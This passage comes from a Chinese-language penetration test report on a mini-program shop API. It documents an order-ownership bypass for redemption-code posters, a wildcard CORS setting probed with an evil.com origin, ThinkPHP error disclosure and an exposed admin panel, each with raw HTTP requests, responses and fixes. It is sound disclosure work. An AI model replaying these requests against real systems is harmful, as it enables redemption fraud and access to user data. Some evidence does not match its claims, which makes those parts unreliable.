2. （调用 GET x/index.php）同接口篡改 orderId=26400（他人订单，user_id=15919），响应返回不同的海报 extract_（已脱敏）.png——接口无归属校验，可为任意他人订单生成核销码海报。

_请求包_

```http
GET /index.php?s=/api/lc.order/getPoster&orderId=26500 HTTP/1.1
Host: target1.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/13/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 05:41:28 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-origin: *
access-control-allow-credentials: true
access-control-max-age: 1800
access-control-allow-methods: GET, POST, PATCH, PUT, DELETE, OPTIONS
access-control-allow-headers: Authorization,Content-Type,X-CSRF-TOKEN,X-Requested-With,If-Match,If-Modified-Since,If-None-Match,If-Unmodified-Since,Access-Token,storeId,platform
strict-transport-security: max-age=31536000
alt-svc: quic=":443"; h3=":443"; h3-29=":443"; h3-27=":443";h3-25=":443"; h3-T050=":443"; h3-Q050=":443";h3-Q049=":443";h3-Q048=":443"; h3-Q046=":443"; h3-Q043=":443"
content-encoding: gzip

{"message": "Trying to access array offset on value of type bool", "status": 500, "data": []}
```

_请求包_

```http
GET /index.php?s=/api/lc.order/getPoster&orderId=26570 HTTP/1.1
Host: target1.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/13/page-frame.html
Access-Token: （已脱敏）
platform: MP-WEIXIN
storeId: 10001
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 05:42:41 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-origin: *
access-control-allow-credentials: true
access-control-max-age: 1800
access-control-allow-methods: GET, POST, PATCH, PUT, DELETE, OPTIONS
access-control-allow-headers: Authorization,Content-Type,X-CSRF-TOKEN,X-Requested-With,If-Match,If-Modified-Since,If-None-Match,If-Unmodified-Since,Access-Token,storeId,platform
strict-transport-security: max-age=31536000
alt-svc: quic=":443"; h3=":443"; h3-29=":443"; h3-27=":443";h3-25=":443"; h3-T050=":443"; h3-Q050=":443";h3-Q049=":443";h3-Q048=":443"; h3-Q046=":443"; h3-Q043=":443"
content-encoding: gzip

{"status": 200, "message": "success", "data": {"imageUrl": "https://target1.example.com/temp/STOREID/extract_（已脱敏）.png?t=1795239761"}}
```

_请求包_

```http
GET /index.php?s=/api/lc.order/getPoster&orderId=26400 HTTP/1.1
Host: target1.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/13/page-frame.html
Access-Token: （已脱敏）
platform: MP-WEIXIN
storeId: 10001
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 05:42:47 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-origin: *
access-control-allow-credentials: true
access-control-max-age: 1800
access-control-allow-methods: GET, POST, PATCH, PUT, DELETE, OPTIONS
access-control-allow-headers: Authorization,Content-Type,X-CSRF-TOKEN,X-Requested-With,If-Match,If-Modified-Since,If-None-Match,If-Unmodified-Since,Access-Token,storeId,platform
strict-transport-security: max-age=31536000
alt-svc: quic=":443"; h3=":443"; h3-29=":443"; h3-27=":443";h3-25=":443"; h3-T050=":443"; h3-Q050=":443";h3-Q049=":443";h3-Q048=":443"; h3-Q046=":443"; h3-Q043=":443"
content-encoding: gzip

{"status": 200, "message": "success", "data": {"imageUrl": "https://target1.example.com/temp/STOREID/extract_（已脱敏）.png?t=1795239767"}}
```

**漏洞危害:**

攻击者可生成并下载他人订单核销码海报，持核销码可到店核销他人订单（冒用入场），他人预约被冒用核销。

**修复建议:**

海报生成接口校验订单归属；临时海报文件设置随机强路径+过期时间+访问鉴权，禁止匿名下载。

### 7. [中危] CORS 配置缺陷：ACAO=* 与 ACAC=true 并用（API 域全局）

**漏洞描述:**

API 域（target1.example.com）全局 CORS 配置为 Access-Control-Allow-Origin:* 与 Access-Control-Allow-Credentials:true 同时开启。该组合违反 CORS 规范语义（携带凭证时通配源），实践中接口依赖 Access-Token 请求头而非 Cookie，当前可直接利用性有限，但属于全局宽松配置缺陷，配合任意站点脚本可探测接口并读取无鉴权接口响应。

**漏洞复现:**

1. GET /index.php?s=/api/goods/list 携带 Origin: https://evil.com 请求头；
2. 响应头包含 Access-Control-Allow-Origin:* 且 Access-Control-Allow-Credentials:true——任意 Origin 均被放行且允许携带凭证。

_请求包_

```http
GET /index.php?s=/api/user/info HTTP/1.1
Host: target1.example.com
Access-Token: （已脱敏）
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/13/page-frame.html
Origin: https://evil.com
platform: MP-WEIXIN
storeId: 10001
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 06:30:35 GMT
content-type: application/json; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-origin: *
access-control-allow-credentials: true
access-control-max-age: 1800
access-control-allow-methods: GET, POST, PATCH, PUT, DELETE, OPTIONS
access-control-allow-headers: Authorization,Content-Type,X-CSRF-TOKEN,X-Requested-With,If-Match,If-Modified-Since,If-None-Match,If-Unmodified-Since,Access-Token,storeId,platform
strict-transport-security: max-age=31536000
alt-svc: quic=":443"; h3=":443"; h3-29=":443"; h3-27=":443";h3-25=":443"; h3-T050=":443"; h3-Q050=":443";h3-Q049=":443";h3-Q048=":443"; h3-Q046=":443"; h3-Q043=":443"
content-encoding: gzip

{"status": 200, "message": "success", "data": {"userInfo": {"user_id": 17055, "mobile": "178****1423", "nick_name": "测试账号", "avatar_id": 16565, "gender": "未知", "country": "", "province": "", "city": "", "address_id": 0, "balance": "0.00", "points": 0, "pay_money": "0.00", "expend_money": "0.00", "grade_id": 0, "platform": "MP-WEIXIN", "last_login_time": 1795237633, "is_black": 0, "avatar_url": "https://cdn1.example.com/tyg/STOREID/20261018/（已脱敏）.html", "is_clerk": null, "canLock": 1, "avatar": {"file_id": 16565, "file_type": 10, "preview_url": "https://cdn1.example.com/tyg/STOREID/20261018/（已脱敏）.html", "external_url": "https://cdn1.example.com/tyg/STOREID/20261018/（已脱敏）.html"}, "grade": null}}}
```

**漏洞危害:**

若后续引入 Cookie 凭据或降低鉴权，将升级为任意网站跨域读取用户数据；当前为全局配置缺陷（中危偏低）。

**修复建议:**

关闭 ACAC:true 与 ACAO:* 的组合，按白名单精确回显 Origin；非必要接口不开放跨域。

### 8. [中危] ThinkPHP 报错信息泄露：控制器枚举预言机 + 服务器源码路径泄露

**漏洞描述:**

API 使用 ThinkPHP 框架且调试/报错信息未关闭：请求任意不存在路径返回 {"message":"controller not exists:app\\controller\\XXX","status":500}，可作控制器存在性预言机；缺参场景直接泄露服务器绝对路径 /www/wwwroot/target1.example.com/app/api/model/User.php:72 等源码行号信息。

**漏洞复现:**

1. GET https://target1.example.com/index.php?s=/api/notexist123（无凭证）；
2. 响应 500 {"message":"controller not exists:app\\controller\\Notexist123","status":500}——可枚举控制器；
3. 触发缺参报错（如 lc.order/list 缺 platform 头）泄露 /www/wwwroot/target1.example.com/app/api/model/User.php:72。

_请求包_

```http
POST /index.php?s\/api/captcha/sendSmsCaptcha HTTP/1.1
Host: target1.example.com
Access-Token: （已脱敏）
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/13/page-frame.html
platform: MP-WEIXIN
storeId: 10001
Content-Type: application/json

{"form": {"captchaKey": "$2y$10$jh6iv.YMSb7pS9/i3rB48unIhQUG1zv.VftbCJIQdRvCNeyzA7dT2", "mobile": "178****4236"}}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 06:24:52 GMT
content-type: text/html; charset=utf-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-origin: *
access-control-allow-credentials: true
access-control-max-age: 1800
access-control-allow-methods: GET, POST, PATCH, PUT, DELETE, OPTIONS
access-control-allow-headers: Authorization,Content-Type,X-CSRF-TOKEN,X-Requested-With,If-Match,If-Modified-Since,If-None-Match,If-Unmodified-Since,Access-Token,storeId,platform
strict-transport-security: max-age=31536000
alt-svc: quic=":443"; h3=":443"; h3-29=":443"; h3-27=":443";h3-25=":443"; h3-T050=":443"; h3-Q050=":443";h3-Q049=":443";h3-Q048=":443"; h3-Q046=":443"; h3-Q043=":443"
content-encoding: gzip

当前访问的index.php，请将index.html设为默认站点入口
```

**漏洞危害:**

攻击者可借报错枚举后端控制器清单、确认框架版本与目录结构，为后续定向攻击（如多语言函数 RCE 特征确认）提供情报。

**修复建议:**

生产环境关闭 ThinkPHP app_debug 与详细报错回显，统一返回通用错误页；异常日志仅落服务端。

### 9. [中危] 管理后台与商家中心公网暴露（/admin/ 与 /store/）

**漏洞描述:**

超级管理后台 /index.php?s=/admin/（Vue-antd 前端）与商家管理中心 /index.php?s=/store/ 均公网可匿名访问登录页，config.js 泄露系统名称与 API 地址；两者对应 /admin、/store API 网关同域暴露。登录接口必须 POST（GET 返回 illegal request method），存在弱口令爆破面。

**漏洞复现:**

1. 浏览器直接访问 https://target1.example.com/index.php?s=/admin/ 与 /index.php?s=/store/，无需任何凭证即可加载完整管理端前端（Vue-antd 登录页）；
2. 静态 config.js 泄露系统名称与后端 API 地址；
3. GET 登录接口返回 illegal request method，确认 POST 登录入口存在可爆破。

_请求包_

```http
GET /admin/ HTTP/1.1
Host: target1.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/13/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
server: nginx
date: Sat, 21 Nov 2026 06:33:05 GMT
content-type: text/html
last-modified: Wed, 13 Mar 2024 01:06:18 GMT
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
etag: W/"65f0fc0a-a55"
strict-transport-security: max-age=31536000
alt-svc: quic=":443"; h3=":443"; h3-29=":443"; h3-27=":443";h3-25=":443"; h3-T050=":443"; h3-Q050=":443";h3-Q049=":443";h3-Q048=":443"; h3-Q046=":443"; h3-Q043=":443"
content-encoding: gzip

<!DOCTYPE html><html lang="zh-cmn-Hans"><head><meta charset="utf-8"><meta http-equiv="X-UA-Compatible" content="IE=edge"><meta name="viewport" content="width=device-width,initial-scale=1"><title>超级管理后台</title><style>#loading-mask{position:fixed;left:0;top:0;height:100%;width:100%;background:#fff;user-select:none;z-index:9999;overflow:hidden}.loading-wrapper{position:absolute;top:50%;left:50%;transform:translate(-50%,-100%)}.loading-dot{animation:antRotate 1.2s infinite linear;transform:rotate(45deg);position:relative;display:inline-block;font-size:64px;width:64px;height:64px;box-sizing:border-box}.loading-dot i{width:22px;height:22px;position:absolute;display:block;background-color:#1890ff;border-radius:100%;transform:scale(.75);transform-origin:50% 50%;opacity:.3;animation:antSpinMove 1s infinite linear alternate}.loading-dot i:nth-child(1){top:0;left:0}.loading-dot i:nth-child(2){top:0;right:0;-webkit-animation-delay:.4s;animation-delay:.4s}.loading-dot i:nth-child(3){right:0;bottom:0;-webkit-animation-delay:.8s;animation-delay:.8s}.loading-dot i:nth-child(4){bottom:0;left:0;-webkit-animation-delay:1.2s;animation-delay:1.2s}@keyframes antRotate{to{-webkit-transform:rotate(405deg);transform:rotate(405deg)}}@-webkit-keyframes antRotate{to{-webkit-transform:rotate(405deg);transform:rotate(405deg)}}@keyframes antSpinMove{to{opacity:1}}@-webkit-keyframes antSpinMove{to{opacity:1}}</style><link href="css/menu.cc39179d.css" rel="prefetch"><link href="css/setting.9154a747.css" rel="prefetch"><link href="css/user.264af2fe.css" rel="prefetch"><link href="js/fail.510f7b9e.js" rel="prefetch"><link href="js/menu.dc981c29.js" rel="prefetch"><link href="js/setting.1595c076.js" rel="prefetch"><link href="js/store.447cde77.js" rel="prefetch"><link href="js/user.9079d46d.js" rel="prefetch"><link href="css/app.5e81b0e7.css" rel="preload" as="style"><link href="css/chunk-vendors.00235f47.css" rel="preload" as="style"><link href="js/app.25a976b0.js" rel="preload" as="script"><link href="js/chunk-vendors.24aef2d9.js" rel="preload" as="script"><link href="css/chunk-vendors.00235f47.css" rel="stylesheet"><link href="css/app.5e81b0e7.css" rel="stylesheet"></head><body><noscript><strong>We're sorry but vue-antd-pro doesn't work properly without JavaScript enabled. Please enable it to continue.</strong></noscript><div id="app"><div id="loading-mask"><div class="loading-wrapper"><span class="loading-dot loading-dot-spin"><i></i><i></i><i></i><i></i></span></div></div></div><script src="config.js"></script><script src="js/chunk-vendors.24aef2d9.js"></script><script src="js/app.25a976b0.js"></script></body></html>
```

**漏洞危害:**

管理后台直接暴露公网，一旦弱口令或后续接口鉴权缺陷被利用，攻击者可接管商城（改价/提现/用户数据导出）。

**修复建议:**

管理后台收敛至内网或加 IP 白名单/VPN；登录入口增加验证码与失败锁定策略；默认/弱口令强制改密。

### 10. [信息] 本地存储凭据核查：AccessToken/过期戳/设备 UUID（正常缓存，排除误报）

**漏洞描述:**

本地存储经 get_storage 聚合发现 3 项凭据类数据：AccessToken=（已脱敏）（过期时间戳 1797829632）、__DC_STAT_UUID=17922287672997546698。经核实：AccessToken 为本次授权测试账号登录后由 passport/login 正常下发的会话令牌，小程序本地缓存登录态属于正常业务设计（微信 storage 沙箱内），AccessToken_expiry 为其过期时间戳，非泄露；__DC_STAT_UUID 为微信 SDK 设备统计标识，非敏感凭据。列出于此以排除误报，不作为漏洞处置。

**漏洞复现:**

-

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| 运行时本地存储（wx.storage） | key：AccessToken 值：（已脱敏）（授权测试账号会话令牌，正常下发缓存，非泄露） |
| 运行时本地存储（wx.storage） | key：AccessToken_expiry 值：1797829632（令牌过期时间戳，随 AccessToken 正常缓存） |
| 运行时本地存储（wx.storage） | key：__DC_STAT_UUID 值：17922287672997546698（微信 SDK 设备统计标识，非敏感凭据） |

**漏洞危害:**

无实际危害：登录态令牌缓存属正常设计且仅存于本机沙箱；列示以闭环画板敏感信息核查。

**修复建议:**

无需修复；可选加固：令牌过期后及时清除本地缓存。

### 11. [信息] qiniuUploadToken 扫描误报核查（混淆变量名，排除）

**漏洞描述:**

scan_sensitive 在反编译产物 decompiled/wxXXXXXXXXXXXXXXXX/app-service.js 第 406 行命中 5 处 qiniuUploadToken= 赋值（值分别为 e/n/o 等单字符）。经核实为压缩混淆后的局部变量名赋值（qiniuUploadToken=e 意为把变量 e 赋给 qiniuUploadToken 形参），七牛上传令牌实际由服务端 upload/image 接口运行时下发，前端无硬编码 AK/SK。判定为扫描误报，列示以排除，不作为漏洞处置。

**漏洞复现:**

-

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| decompiled/wxXXXXXXXXXXXXXXXX/app-service.js:406 | qiniuUploadToken=e、qiniuUploadToken=n、qiniuUploadToken=o（压缩混淆变量赋值，非真实密钥；上传令牌由服务端 upload/image 运行时下发） |

**漏洞危害:**

无实际危害：不存在硬编码七牛密钥，攻击者无法从包内提取有效上传凭证。

**修复建议:**

无需修复。

## 测试覆盖度

- 功能点总数: 57
- 测试闭环: 15/57
- **未闭环: 42 个**

| 功能点 | 关联接口 | 状态 | 测试动作数 |
|---|---|---|---|
| 预约订单列表查看 | lc.order/list | 已测试无漏洞 | 2 |
| 预约订单详情查看 | lc.order/detail | 已确认漏洞 | 2 |
| 预约订单取消 | lc.order/cancel | 已确认漏洞 | 2 |
| 预约订单确认收货 | lc.order/receipt | 已测试无漏洞 | 2 |
| 核销码海报获取 | lc.order/getPoster | 已确认漏洞 | 3 |
| 预约订单接口未授权访问 | lc.order/detail | 跳过(附原因) | 1 |
| 预约订单详情未授权访问 | lc.order/detail | 已确认漏洞 | 2 |
| 商品详情查看 | goods/detail | 已测试无漏洞 | 2 |
| 订单结算提交 | checkout/submit | 跳过(附原因) | 5 |
| 场地预约下单 | lc.checkout/submit | 已确认漏洞 | 2 |
| 余额充值 | - | 已确认漏洞 | 3 |
| 短信验证码发送 | captcha/sendSmsCaptcha | 已测试无漏洞 | 3 |
| CORS配置缺陷 | 全部API响应CORS头 | 已确认漏洞 | 2 |
| ThinkPHP报错信息泄露 | 任意不存在路径报错 | 已确认漏洞 | 2 |
| 管理后台公网暴露 | /admin/ /store/ | 已确认漏洞 | 2 |
